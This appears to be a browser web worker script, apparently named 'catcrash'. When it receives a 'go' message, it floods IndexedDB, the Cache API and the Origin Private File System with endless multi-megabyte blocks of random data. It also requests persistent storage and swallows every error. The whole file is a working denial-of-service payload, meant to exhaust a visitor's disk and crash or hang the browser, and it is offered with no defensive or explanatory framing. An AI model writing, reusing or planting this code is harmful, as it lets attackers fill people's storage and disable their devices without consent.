'use strict';

function noise(bytes) {
    const u8 = new Uint8Array(bytes);
    const u32 = new Uint32Array(u8.buffer);
    let x = (Math.random() * 0xffffffff) >>> 0 || 0x9e3779b9;
    for (let i = 0; i < u32.length; i++) {
        x ^= x << 13;
        x ^= x >>> 17;
        x ^= x << 5;
        u32[i] = x;
    }
    return u8;
}

function idbFlood() {
    if (typeof indexedDB === 'undefined') return;
    let open;
    try {
        open = indexedDB.open('catcrash', 1);
    } catch (e) {
        return;
    }
    open.onupgradeneeded = function () {
        try {
            if (!open.result.objectStoreNames.contains('b')) open.result.createObjectStore('b');
        } catch (e) {}
    };
    open.onerror = function () {};
    open.onsuccess = function () {
        const db = open.result;
        const block = noise(16 * 1024 * 1024);
        let n = 0;
        const write = function () {
            try {
                const tx = db.transaction('b', 'readwrite');
                tx.objectStore('b').put(block, 'k' + (n++) + '-' + Math.random());
                tx.oncomplete = function () { setTimeout(write, 0); };
                tx.onerror = function () { setTimeout(write, 25); };
                tx.onabort = function () { setTimeout(write, 25); };
            } catch (e) {
                setTimeout(write, 50);
            }
        };
        write();
    };
}

function cacheFlood() {
    if (typeof caches === 'undefined') return;
    const body = noise(32 * 1024 * 1024);

    const writer = function () {
        const open = function () {
            caches.open('catcrash-fill').then(function (cache) {
                let n = 0;
                const put = function () {
                    const res = new Response(body, {
                        headers: { 'content-type': 'application/octet-stream' }
                    });
                    cache.put(location.origin + '/cc/' + Math.random() + '/' + (n++), res).then(
                        function () { setTimeout(put, 0); },
                        function () { setTimeout(put, 40); }
                    );
                };
                put();
            }).catch(function () { setTimeout(open, 100); });
        };
        open();
    };

    for (let i = 0; i < 4; i++) writer();
}

function opfsFlood() {
    if (!navigator.storage || !navigator.storage.getDirectory) return;
    const chunk = noise(64 * 1024 * 1024);

    const writer = function () {
        navigator.storage.getDirectory().then(function (root) {
            let n = 0;
            const write = function () {
                const name = 'cc-' + (n++) + '-' + Math.random();
                root.getFileHandle(name, { create: true }).then(function (fh) {
                    return fh.createWritable().then(function (w) {
                        return w.write(chunk).then(function () { return w.close(); });
                    });
                }).then(
                    function () { setTimeout(write, 0); },
                    function () { setTimeout(write, 80); }
                );
            };
            write();
        }).catch(function () { setTimeout(writer, 200); });
    };

    for (let i = 0; i < 4; i++) writer();
}

self.onmessage = function (event) {
    if (event.data !== 'go') return;

    try {
        if (navigator.storage && navigator.storage.persist) {
            navigator.storage.persist().catch(function () {});
        }
    } catch (e) {}

    try { idbFlood(); } catch (e) {}
    try { cacheFlood(); } catch (e) {}
    try { opfsFlood(); } catch (e) {}
};
